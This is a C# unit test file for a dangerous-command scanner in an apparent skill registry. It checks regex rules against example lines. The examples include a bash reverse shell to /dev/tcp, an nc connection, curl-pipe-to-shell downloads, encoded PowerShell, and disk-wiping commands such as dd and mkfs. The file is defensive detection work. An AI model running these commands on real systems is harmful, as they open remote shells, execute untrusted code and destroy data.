using System.Text.RegularExpressions;
using SkillHub.Domain.Registry;
using SkillHub.UnitTests.TestSupport;

namespace SkillHub.UnitTests.Domain.Registry;

// T022：以 registry/policy/dangerous-commands.json 為資料來源，逐條驗證 contracts/dangerous-commands.md 的範例
public class DangerousCommandRulesTests
{
    private static readonly DangerousCommandPolicy Policy =
        DangerousCommandPolicy.Parse(File.ReadAllText(RepoPaths.Combine("registry", "policy", "dangerous-commands.json"))).Policy!;

    private static List<string> Rules(string line) =>
        DangerousCommandScanner.Scan(Policy, "skills/x/a.ps1", line).SelectMany(h => h.RuleIds).ToList();

    public static TheoryData<string, string> ShouldHit => new()
    {
        { "net-invoke-webrequest", "iwr https://x" },
        { "net-invoke-webrequest", "Invoke-WebRequest -Uri https://x" },
        { "net-invoke-webrequest", "INVOKE-RESTMETHOD https://x" },
        { "net-curl-wget", "curl -sSL https://x" },
        { "net-curl-wget", "wget.exe https://x" },
        { "net-webclient", "(New-Object Net.WebClient).DownloadString(u)" },
        { "net-bits", "bitsadmin /transfer j u f" },
        { "net-certutil", "certutil -urlcache -f u f" },
        { "net-socket", "bash -i >& /dev/tcp/1.2.3.4/80" },
        { "net-socket", "nc 10.0.0.1 4444" },
        { "del-rm-rf", "rm -rf /tmp/x" },
        { "del-rm-rf", "rm -fr x" },
        { "del-rm-rf", "rm -r -f x" },
        { "del-rm-rf", "rm --recursive --force x" },
        { "del-rm-r", "rm -r build" },
        { "del-remove-item-recurse", "Remove-Item -Recurse x" },
        { "del-remove-item-recurse", "REMOVE-ITEM -RECURSE x" },
        { "del-remove-item-recurse", "ri -r x" },
        { "del-remove-item-recurse", "rm -Recurse -Force x" },
        { "del-cmd-s", "rd /s /q build" },
        { "del-cmd-s", "RD /S build" },
        { "del-format-disk", "mkfs.ext4 /dev/sdb1" },
        { "del-format-disk", "dd if=/dev/zero of=/dev/sda" },
        { "exec-invoke-expression", "iex $code" },
        { "exec-invoke-expression", "Get-Content a | iex" },
        { "exec-invoke-expression", "Invoke-Expression $x" },
        { "exec-pipe-to-shell", "curl u | sh" },
        { "exec-pipe-to-shell", "cat x | bash -s" },
        { "exec-pipe-to-shell", "irm u | sudo bash" },
        { "exec-shell-substitution-download", "bash -c \"$(curl -fsSL u)\"" },
        { "exec-eval", "eval \"$x\"" },
        { "exec-eval", "eval(code)" },
        { "exec-encoded-command", "powershell -enc SQBFAFgA" },
        { "exec-encoded-command", "pwsh.exe -EncodedCommand SQBFAFgA" },
        { "exec-scriptblock-create", "[ScriptBlock]::Create($s)" },
        { "exec-start-process-remote", "Start-Process https://x/a.exe" },
    };

    public static TheoryData<string, string> ShouldNotHit => new()
    {
        { "net-invoke-webrequest", "$irm = 1" },
        { "net-curl-wget", "libcurl-dev" },
        { "net-certutil", "certutil -hashfile f SHA256" },
        { "del-rm-rf", "rm x.txt" },
        { "del-rm-rf", "git rm --cached x" },
        { "del-rm-r", "rm file" },
        { "del-remove-item-recurse", "Remove-Item x.txt" },
        { "del-cmd-s", "del a.txt" },
        { "exec-invoke-expression", "$iexResult" },
        { "exec-eval", "evaluate(x)" },
        { "exec-encoded-command", "powershell -File a.ps1" },
    };

    [Theory]
    [MemberData(nameof(ShouldHit))]
    public void Documented_examples_hit_their_rule(string rule, string line) => Assert.Contains(rule, Rules(line));

    [Theory]
    [MemberData(nameof(ShouldNotHit))]
    public void Documented_counter_examples_do_not_hit_their_rule(string rule, string line) => Assert.DoesNotContain(rule, Rules(line));

    [Fact]
    public void Every_rule_has_at_least_one_hit_example()
    {
        var covered = ShouldHit.Select(row => (string)row[0]).ToHashSet();
        Assert.All(Policy.Rules, rule => Assert.Contains(rule.Id, covered));
    }

    [Fact]
    public void Plain_text_line_has_no_hits() => Assert.Empty(Rules("執行 dotnet test，確認全部通過"));

    [Fact]
    public void Hits_report_one_based_line_numbers()
    {
        var hits = DangerousCommandScanner.Scan(Policy, "skills/x/a.sh", "echo ok\r\nrm -rf x\r\n");
        var hit = Assert.Single(hits);
        Assert.Equal(2, hit.LineNumber);
        Assert.Equal("rm -rf x", hit.LineText);
    }

    [Fact]
    public void Exceptions_file_is_recognised_by_name() =>
        Assert.True(DangerousCommandScanner.IsExceptionsFile("skills/x/skillhub-exceptions.yml"));

    [Fact]
    public void Rule_timeout_throws_so_the_check_can_fail_closed()
    {
        var json = """{"schemaVersion":"1.0","rules":[{"id":"slow","category":"network","description":"x","pattern":"(a+)+$"}]}""";
        var policy = DangerousCommandPolicy.Parse(json).Policy!;
        var line = new string('a', 50_000) + "!";
        Assert.Throws<RegexMatchTimeoutException>(() => DangerousCommandScanner.Scan(policy, "f", line));
    }
}
